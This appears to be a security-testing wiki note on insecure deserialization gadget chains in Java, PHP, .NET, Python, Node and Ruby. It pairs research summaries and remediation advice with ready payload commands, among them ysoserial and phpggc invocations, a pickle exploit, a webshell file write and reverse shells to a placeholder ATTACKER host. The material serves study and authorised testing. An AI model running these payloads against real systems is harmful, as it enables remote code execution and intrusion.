# Insecure Deserialization Chains

Serialization turns an in-memory object (its type + fields) into a byte/text stream so it can be stored or sent over the wire. **Deserialization** rebuilds the object from that stream. The danger: if attacker-controlled bytes are deserialized, the runtime will instantiate arbitrary objects and run their lifecycle/"magic" callbacks. By chaining objects whose callbacks call other useful methods, an attacker reaches a dangerous **sink** (command exec, file write, SSRF) — a **gadget chain**. The attacker never needs the target's source classes; only that the gadget classes exist on the classpath/include path.

> Core rule: **deserializing untrusted data == potential RCE.** The fix is never "validate the blob" — it's "don't deserialize untrusted input."

---

## Recognizing serialized data per language

| Language / format | Magic bytes / signature | Base64 prefix | Notes |
|---|---|---|---|
| **Java** (native) | `AC ED 00 05` (hex) | `rO0AB...` | `rO0` = base64 of `0xACED0005`. Look in cookies, hidden fields, ViewState-like blobs, `Content-Type: application/x-java-serialized-object` |
| **PHP** | `O:8:"ClassName":N:{...}` | — | `O:` object, `a:` array, `s:` string, `i:` int. `__PHP_Incomplete_Class` errors leak it |
| **.NET** `BinaryFormatter` | `00 01 00 00 00 FF FF FF FF` | `AAEAAAD/////` | Also `LosFormatter`/`ObjectStateFormatter` = ASP.NET **ViewState** (`__VIEWSTATE`) |
| **.NET** `Json.NET`/`DataContract` | `$type` key present | — | `TypeNameHandling != None` is the bug |
| **Python** `pickle` | `\x80\x04` (proto 4), opcodes `c...R.` | `gAS...` / `gA...` | ends in `.` (STOP). `cos\nsystem\n` is a classic tell |
| **Node** `node-serialize` | `_$$ND_FUNC$$_` | — | Serialized JS function string |
| **Ruby** `Marshal` | `\x04\x08` | `BAh...` | `BAh` = base64 of `0x0408` |
| **Ruby** `YAML`/Psych | `--- !ruby/object:` | — | `!ruby/hash`, `!ruby/object:Gem::...` |

Quick triage: base64-decode any opaque token and check the first bytes.

```bash
echo "rO0ABXNyAB..." | base64 -d | xxd | head    # Java -> ac ed 00 05
echo "gASV..."        | base64 -d | xxd | head    # Python pickle -> 80 04
```

---

## Gadget-chain theory: source -> gadget -> sink

```text
SOURCE        the entrypoint callback the runtime auto-invokes on deserialize
              Java:   readObject() / readResolve() / readExternal()
              PHP:    __wakeup() / __destruct() / __toString()
              .NET:   set on deserialize via [OnDeserialized] / IDeserializationCallback
              Python: __reduce__() (defines how to reconstruct)

GADGET(s)     chained method calls inside library classes that pass control/data
              along (e.g. a Comparator that invokes a Transformer that reflects
              a Method...). Pure "live off the land" using whatever is on the classpath.

SINK          the dangerous primitive reached at the end
              Runtime.exec / ProcessBuilder, eval, system(), file write, ldap/JNDI lookup,
              InvokerTransformer -> Method.invoke
```

A working chain = a serialized object graph where SOURCE auto-fires and the field values steer execution through GADGETs into the SINK. Tools like **ysoserial** / **phpggc** ship pre-built chains so you don't reverse-engineer libraries by hand.

---

## Java

### Why `readObject` is dangerous
`ObjectInputStream.readObject()` reconstructs the full object graph and calls each class's custom `readObject(ObjectInputStream)`. If a gadget class on the classpath does interesting work in its callbacks (Apache Commons Collections `InvokerTransformer`, Spring, Groovy, etc.), the chain fires before your app code ever validates anything.

### ysoserial
```bash
# Pick a chain by library present on the target classpath
java -jar ysoserial.jar CommonsCollections1 'curl http://ATTACKER/pwned' > cc1.bin
java -jar ysoserial.jar CommonsCollections6 'nc ATTACKER 443 -e /bin/sh' > cc6.bin
java -jar ysoserial.jar Groovy1   'id' > g1.bin
java -jar ysoserial.jar Spring1   'id' > s1.bin

# Deliver: raw to a Java endpoint
curl -s --data-binary @cc6.bin -H 'Content-Type: application/x-java-serialized-object' http://target/endpoint

# Or base64 it into a cookie/param
base64 -w0 cc6.bin
```

### Blind detection with URLDNS
`URLDNS` has **no library dependency and no RCE** — it just forces a DNS lookup during deserialization. Perfect zero-impact probe to confirm "is this blob deserialized?"
```bash
java -jar ysoserial.jar URLDNS "http://$(whoami).deser.ATTACKER.oastify.com" > urldns.bin
base64 -w0 urldns.bin
# A DNS hit on your Burp Collaborator / interactsh = the input IS deserialized
```

---

## PHP object injection

Triggered when `unserialize()` is fed user input. The attacker injects an object of any class the app autoloads; PHP fires its **magic methods**.

| Magic method | Fires when |
|---|---|
| `__wakeup()` | immediately on `unserialize()` (best SOURCE) |
| `__destruct()` | when object is GC'd / script ends (very common SOURCE) |
| `__toString()` | object used as a string |
| `__call()` / `__get()` | inaccessible method/property accessed |

A **POP chain** (Property-Oriented Programming) wires these together: `__destruct` calls `$this->handler->close()`, you set `handler` to another gadget whose `close()` writes a file or evals input.

### Manual payload anatomy
```php
O:4:"Evil":1:{s:3:"cmd";s:6:"whoami";}
//  ^class len/name  ^1 prop  ^prop name+len   ^string value
```
Tamper a known object: bump/shrink string lengths, swap class names, nest objects. If `__wakeup` does a length check (a weak PHP <7.0.x bypass, CVE-2016-7124), set the property count higher than actual to skip `__wakeup`.

### phpggc (PHP Generic Gadget Chains)
```bash
phpggc -l                                  # list available chains (Laravel, Symfony, Monolog, WordPress, Guzzle...)
phpggc Monolog/RCE1 system id              # RCE via Monolog gadget
phpggc Laravel/RCE9 system 'id'            # Laravel framework chain
phpggc -b Monolog/RCE1 system id           # base64 output for transport
phpggc -u Monolog/RCE1 system id           # URL-encoded
phpggc Guzzle/FW1 /var/www/html/sh.php /path/to/local/shell.php   # file write
phpggc -f -a Laravel/RCE9 system id        # fast-destruct + ascii-safe
```
Common sinks via phpggc: RCE (system/exec), FW (file write/upload), FD (file delete), SQLI.

---

## .NET

`BinaryFormatter.Deserialize`, `LosFormatter`, `ObjectStateFormatter`, `SoapFormatter`, `NetDataContractSerializer`, and `Json.NET` with `TypeNameHandling.All/Auto` are all exploitable. ASP.NET **ViewState** (`__VIEWSTATE`) uses `LosFormatter` — if the machineKey leaks or MAC validation is off, you sign your own gadget.

### ysoserial.net
```powershell
# TypeConfuseDelegate is the go-to BinaryFormatter chain
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "calc.exe"
ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "powershell -e <b64>" -o base64

# Json.NET when TypeNameHandling is enabled
ysoserial.exe -f Json.Net -g ObjectDataProvider -c "calc" -o raw

# ViewState — needs the machineKey (validationkey/decryptionkey)
ysoserial.exe -p ViewState -g TextFormattingRunProperties \
  -c "cmd /c nslookup x.oastify.com" \
  --generator="<__VIEWSTATEGENERATOR>" \
  --validationkey="<KEY>" --validationalg="SHA1"
```
`TypeConfuseDelegate` abuses a sorted collection whose comparator delegate is confused into invoking `Process.Start` — the canonical no-dependency .NET chain.

### Beyond public gadgets: bypassing hardened `SerializationBinder` block-lists

The chains above assume `TypeNameHandling`/`BinaryFormatter` is wide open. A common hardening step is a custom `SerializationBinder` (Json.NET) or an `ISerializationSurrogate`/allow-list that blocks the *public* gadget classes ysoserial.net ships. Piotr Bazydlo's Hexacon 2023 research on SolarWinds Orion Platform is the concrete demonstration of why **"no publicly known gadget" is not the same as "not exploitable"** — the block-list was bypassed four separate times, each round finding a *new*, application-specific or third-party-library gadget the binder didn't know to block:

- **CVE-2022-38108** — the initial RCE, via a JSON.NET gadget chain not covered by the shipped block-list.
- Three follow-on binder-hardening bypasses after each patch — **CVE-2022-38111**, **CVE-2022-47503**, **CVE-2022-47507**, **CVE-2023-23836** — each finding a fresh gadget the newly-tightened list still let through.
- **CVE-2022-47504** — deserialization used to bypass authentication rather than reach RCE directly.
- Additional pre-auth RCE bugs in the same product chained through the deserialization surface: **CVE-2022-36957**, **CVE-2022-36958**, **CVE-2022-36964**.

Two lessons generalise past this one product:

1. **Gadgets live in third-party libraries the defender never audited for this.** Bazydlo found usable gadgets in Apache NMS's `ActiveMQObjectMessage` (RCE), AWSSDK.Core's `OptimisticLockedTextFile` (arbitrary file read), and Azure.Core's `QueryPartitionProvider` — none of them .NET Framework itself, all of them present because the target application happened to reference that package.
2. **.NET Framework itself still yields new gadgets when searched deliberately**, including `SettingsPropertyValue` (RCE), `SecurityException` (RCE), `CompilerResults` (loads a local DLL), and PropertyGrid/ComboBox/ListBox/CheckedListBox "arbitrary getter call" primitives that chain into the RCE gadgets above; `XamlImageInfo` (RCE); `PictureBox`/`InfiniteProgressPage` (SSRF); and `FileLogTraceListener` (DoS). The same research produced the **first publicly documented RCE-capable gadget chain for .NET ≥ 5** (via `ObjectDataProvider` → `BaseActivationFactory` → `CompilerResults`, loading a remote DLL) — .NET 5+'s removal of `BinaryFormatter` from the framework does not mean deserialization RCE is impossible there, only that the well-known chains no longer apply directly.

**Practical takeaway for testers:** when a target's `SerializationBinder`/allow-list blocks every chain `ysoserial.net -g <name>` offers out of the box, do not conclude the target is safe. Enumerate every library actually referenced by the application (not just .NET Framework base class library types) for classes with interesting `IDeserializationCallback`, `ISerializable`, or property-setter side effects, and build a custom chain — exactly the exercise this research documents against a real, hardened, patched-four-times product.

### SOAPwn — invalid-cast file write and WSDL-driven deserialization via HTTP client proxies

A second Bazydlo research track (watchtowr, 2025) targets a different .NET Framework surface entirely: SOAP web-service clients built on `System.Web.Services.Protocols`, reached not through a serialized blob but through a **proxy URL and a WSDL document the client is told to trust**.

**The invalid-cast bug.** `HttpWebClientProtocol.GetWebRequest(Uri uri)` calls the base `WebClientProtocol.GetWebRequest(uri)`, which in turn calls `WebRequest.Create(uri)` — a protocol-pluggable factory, so a `file://` URI returns a `FileWebRequest` rather than an `HttpWebRequest`. The method then does `webRequest as HttpWebRequest` — a C# `as`-cast that silently evaluates to `null` on a type mismatch instead of throwing — configures HTTP-only properties (proxy, credentials, headers) on that possibly-null local variable, and then **returns the original, untouched `webRequest` regardless of whether the cast succeeded**. If an attacker controls the client's configured proxy `Url` and points it at `file:///Users/Public/poc.txt`, the SOAP client silently switches from making an HTTP request to writing to the local filesystem instead:

- `SoapHttpClientProtocol` / `HttpPostClientProtocol` clients **completely overwrite the target file** — arbitrary file write.
- Every affected client variant is also exposed to **NTLM relay / credential-challenge leak**, since the client still attempts to authenticate against whatever `file://`-adjacent handshake results.
- `DiscoveryClientProtocol` / `HttpGetClientProtocol` clients can theoretically be pushed toward file *read*, but the author assessed this as "extremely hard to exploit" in practice.

Reported to Microsoft in 2024; Microsoft declined to fix it, calling it "an application issue" on the reasoning that "users shouldn't consume untrusted input which can generate and run code" — judged low-impact for lack of a demonstrated real-world vulnerable application.

**The scalable exploitation vector: dynamic WSDL importing.** In July 2025 the same author found the missing piece that turns the invalid-cast bug from a curiosity into pre-auth RCE at scale: .NET Framework's `ServiceDescriptionImporter` will auto-generate a client proxy class from a WSDL document supplied at runtime. If the *entire* WSDL is attacker-controlled — not just the target URL — the attacker can declare the SOAP service's `name` as an arbitrary CLR type expression, e.g. a `System.Collections.Generic.List\`1` generic wrapping an `ExpandedWrapper` of `XamlReader` + `ObjectDataProvider` (the same reflection-gadget family `ysoserial.net`'s `ObjectDataProvider` generator uses). The application compiles and invokes the generated proxy method with attacker-controlled, deserialized arguments — reaching a full gadget-chain sink with no serialized-blob delivery required at all, only a WSDL fetch the application was told to trust.

Real, confirmed-vulnerable products found within days of building the WSDL-import technique:

| Product | Impact |
|---|---|
| Barracuda RMM Service Center | Pre-auth RCE via webshell upload (ASPX/CSHTML variants), unsafe reflection, and `XmlSerializer` + `ExpandedWrapper`/`List<T>.Add` deserialization gadget (the generic-method trick smuggles an otherwise-restricted gadget type past `XmlSerializer`'s type restrictions) |
| Umbraco CMS 8 | Post-auth RCE via CSHTML webshell — the last .NET-Framework-based Umbraco 8 release, described by the author as "probably the most popular .NET CMS solution" |
| Ivanti Endpoint Manager | Post-auth RCE via webshell upload |

PowerShell, SQL Server Integration Services, and code generated by the `wsdl.exe` tool itself were also shown vulnerable to the underlying NTLM-relay/arbitrary-file-write primitive. Microsoft's verbatim response to these reports, and to the near-identical PowerShell report:

> "After careful investigation, this case does not meet Microsoft's bar for immediate servicing due to this is an application issue as users shouldn't consume untrusted input which can generate and run code."

As of the research's publication, Microsoft has declined to patch any of these — the underlying `GetWebRequest` invalid-cast bug remains present in .NET Framework.

> [!important] Why SOAPwn belongs alongside gadget-chain deserialization, not just SSRF
> The invalid-cast bug on its own looks like an SSRF/file-write primitive. What makes it a deserialization chain is the WSDL-import escalation: the attacker is not merely redirecting a fetch, they are supplying the *type definition* the .NET runtime uses to generate and invoke code, reaching the identical `ObjectDataProvider`/`XamlReader` reflection gadgets that `ysoserial.net` generates for `BinaryFormatter`/Json.NET payloads — just delivered through a WSDL document instead of a serialized blob.

---

## Python pickle

`pickle.loads()` will call `__reduce__()` of the object being restored. `__reduce__` returns `(callable, args)` that pickle executes — instant RCE.

```python3
import pickle, os, base64

class Exploit:
    def __reduce__(self):
        return (os.system, ("id; curl http://ATTACKER/x",))

payload = base64.b64encode(pickle.dumps(Exploit()))
print(payload.decode())     # feed to any pickle.loads / PyYAML yaml.load (unsafe) / jsonpickle
```
Also vulnerable: `PyYAML yaml.load()` without `SafeLoader`, `jsonpickle`, `dill`, `shelve`, `numpy.load(allow_pickle=True)`.

---

## Node.js — node-serialize RCE

`node-serialize`'s `unserialize()` will **execute** a serialized function if it contains the `_$$ND_FUNC$$_` marker followed by an Immediately-Invoked Function Expression `()`.

```javascript
// build the payload
var y = {
  rce: function(){
    require('child_process').exec('bash -c "bash -i >& /dev/tcp/ATTACKER/443 0>&1"', function(){});
  }
};
var serialize = require('node-serialize');
console.log(serialize.serialize(y));
```
Then add the trailing `()` to make it self-invoke on deserialize:
```json
{"rce":"_$$ND_FUNC$$_function(){require('child_process').exec('id',function(e,o){console.log(o)})}()"}
```
Drop that JSON into a cookie/body the app passes to `unserialize()`. (`funcster`, `serialize-to-js` have similar issues.)

### Ruby (for completeness)
`Marshal.load(user_input)` and `YAML.load`/`Psych` with `!ruby/object:` tags are exploitable; use the universal gadget chains shipped with **Universal Deserialisation Gadget** research / `Marshal` PoCs. Watch for `Gem::Requirement` / `Gem::Installer` chains.

---

## Detection workflow

1. **Spot the format** — decode every opaque token, check magic bytes (table above).
2. **Confirm it's deserialized** — flip a byte and watch for type/`__PHP_Incomplete_Class`/`ObjectInputStream` errors, or fire a **blind DNS probe** (`URLDNS` for Java; for PHP/`.NET` use a gadget whose SSRF/DNS side effect is observable).
3. **Fingerprint libraries** — error messages, `/composer.json`, JS bundles, JAR names, HTTP headers reveal which gadget chain to pick.
4. **Pick & deliver chain** — match the chain to a present library; start with non-destructive (DNS) then escalate to OOB exec, then interactive shell.

```text
Always prefer out-of-band confirmation (DNS/HTTP callback) before a destructive RCE payload,
especially on a graded/exam target — it proves the bug without risking the host.
```

---

## Remediation

- **Do not deserialize untrusted input.** Use data-only formats (JSON/MessagePack) with plain parsers — no type info in the wire format.
- Java: avoid native serialization; if unavoidable use `ObjectInputFilter` (JEP 290) allow-lists, or libs like `SerialKiller`. Keep Commons-Collections etc. patched/removed.
- PHP: replace `unserialize()` with `json_decode()`; if you must, pass `unserialize($data, ['allowed_classes' => false])`.
- .NET: never use `BinaryFormatter`/`LosFormatter`/`SoapFormatter` (deprecated/banned). For Json.NET keep `TypeNameHandling = None`. Protect ViewState with a secret `machineKey` and `enableViewStateMac`.
- Python/Ruby/Node: never `pickle.loads`/`Marshal.load`/`yaml.load`/`node-serialize.unserialize` on user data; use `yaml.safe_load`, `JSON.parse`, etc.
- Defense-in-depth: sign + MAC serialized blobs with a server-side key, run with least privilege, monitor for gadget class loads.

---

## Payload-generation cheat table

| Target | Tool | Command |
|---|---|---|
| Java RCE | ysoserial | `java -jar ysoserial.jar CommonsCollections6 'id' > p.bin` |
| Java blind | ysoserial | `java -jar ysoserial.jar URLDNS http://x.oastify.com > u.bin` |
| PHP RCE | phpggc | `phpggc -b Monolog/RCE1 system id` |
| PHP file write | phpggc | `phpggc Guzzle/FW1 /var/www/sh.php ./shell.php` |
| .NET RCE | ysoserial.net | `ysoserial.exe -f BinaryFormatter -g TypeConfuseDelegate -c "calc" -o base64` |
| .NET ViewState | ysoserial.net | `ysoserial.exe -p ViewState -g TextFormattingRunProperties -c "cmd" --validationkey=KEY ...` |
| Python pickle | manual | `pickle.dumps(obj_with___reduce__)` |
| Node | node-serialize | craft `_$$ND_FUNC$$_function(){...}()` payload |

## References

- [PortSwigger Web Security Academy — Insecure deserialization](https://portswigger.net/web-security/deserialization)
- [OWASP Cheat Sheet — Deserialization](https://cheatsheetseries.owasp.org/cheatsheets/Deserialization_Cheat_Sheet.html)
- [OWASP WSTG — 4.7.13 Testing for Insecure Deserialization](https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/07-Input_Validation_Testing/13-Testing_for_Insecure_Deserialization)
- [OWASP Top 10:2021 — A08 Software and Data Integrity Failures](https://owasp.org/Top10/A08_2021-Software_and_Data_Integrity_Failures/)
- [ysoserial — Java gadget-chain payload generator](https://github.com/frohoff/ysoserial)
- [PHPGGC — PHP Generic Gadget Chains](https://github.com/ambionics/phpggc)
- [PHP Manual — `unserialize()`](https://www.php.net/manual/en/function.unserialize.php)
- [CWE-502 — Deserialization of Untrusted Data](https://cwe.mitre.org/data/definitions/502.html)
- [Piotr Bazydlo (ZDI) — Exploiting Hardened .NET Deserialization, Hexacon 2023 whitepaper](https://github.com/thezdi/presentations/blob/main/2023_Hexacon/whitepaper-net-deser.pdf)
- [watchtowr — SOAPwn: Pwning .NET Framework Apps Through HTTP Client Proxies And WSDL](https://watchtowr.com/wp-content/uploads/SOAPwnwatchtowr_soappwn-research-whitepaper_10-12-2025.pdf)

---

## Related

- [[ysoserial]]
- [[Server-Side-Request-Forgery]]
- [[Secure-PHP-Development/Readme|Secure PHP Development]] — the defensive counterpart: PHP object injection and how to prevent it
- [[JNDI-Injection-and-Log4Shell]]
- [[Burp-Suite]]
- [[OS-Command-Injection]]
- [[Server-Side-Attacks/Server-Side-Request-Forgery/Protocol-Smuggling-via-SSRF|Protocol Smuggling via SSRF]] — the invalid-cast SOAPwn bug is reached through an attacker-controlled proxy URL, the same fetch-primitive abuse covered there
